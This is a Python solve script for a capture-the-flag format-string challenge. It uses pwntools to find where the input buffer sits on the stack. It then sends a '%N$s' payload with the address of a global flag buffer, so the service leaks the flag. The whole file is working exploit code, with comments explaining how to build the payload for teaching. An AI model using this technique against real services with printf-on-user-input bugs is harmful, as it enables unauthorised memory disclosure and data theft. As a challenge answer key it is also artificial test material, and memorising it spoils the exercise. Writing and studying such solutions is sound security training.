#!/usr/bin/env python3
"""Solution for pwn-easy-fmt-leak ("Greeting Service").

`printf(buf)` with user input as the format string. The flag is read into the
global `flagbuf`, and there is no PIE, so its address is a constant you can
read straight out of the symbol table. The only thing left is a `%s` that
points at it.

Two details that make this the *teaching* version rather than a one-liner:

  * you have to find which variadic argument slot your buffer occupies. Send a
    marker plus a row of `%p` and count until the marker shows up.
  * the pointer has to sit *after* the format spec. A pointer contains NUL
    bytes, and printf stops at the first NUL in the format string — so
    `p64(addr) + b"%s"` prints four bytes and stops. Put `%7$s` first, pad it to
    eight bytes, and let the address follow at the next slot.

Usage:  python3 solution/solve.py [--host 127.0.0.1] [--port 8105]
"""
import argparse
import pathlib
import re
import sys

from pwn import ELF, context, p64, remote

ROOT = pathlib.Path(__file__).resolve().parent.parent
context.log_level = "error"
FLAG_RE = re.compile(r"rectf26\{[^}]+\}")
MARK = b"ZZZZZZZZ"


def prime(io) -> None:
    """Wait for the banner; the prompt line ends in a newline of its own."""
    io.recvuntil(b"say hello:")
    io.recvline()


def find_slot(io, want: int) -> int:
    """Which variadic slot does buf[0:8] land in?"""
    io.send(MARK + b".%p" * 12 + b"\n")
    line = io.recvline().decode("latin-1")
    for i, tok in enumerate(line.split("hello, ")[-1].strip().split(".")[1:], start=1):
        try:
            if int(tok, 16) == want:
                return i
        except ValueError:
            continue
    raise SystemExit("could not find the buffer on the stack")


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", default="127.0.0.1")
    ap.add_argument("--port", type=int, default=8105)
    ap.add_argument("--binary", default=str(ROOT / "dist" / "fmt"))
    args = ap.parse_args()

    elf = ELF(args.binary, checksec=False)
    target = elf.symbols["flagbuf"]
    print(f"[*] flagbuf @ {target:#x}  (no PIE, so this is fixed)")
    print("[*] the flag is loaded into it at startup and never printed")

    io = remote(args.host, args.port)
    prime(io)
    slot = find_slot(io, int.from_bytes(MARK, "little"))
    print(f"[*] our buffer starts at variadic slot {slot}")
    io.close()

    io = remote(args.host, args.port)
    prime(io)
    payload = f"%{slot + 1}$s".encode().ljust(8, b"|") + p64(target)
    print(f"[*] sending %{slot + 1}$s with {target:#x} at slot {slot + 1}")
    io.send(payload + b"\n")
    out = io.recvrepeat(1.5).decode("latin-1", "replace")
    io.close()
    print(out.strip())

    m = FLAG_RE.search(out)
    if not m:
        print("[-] no flag leaked")
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
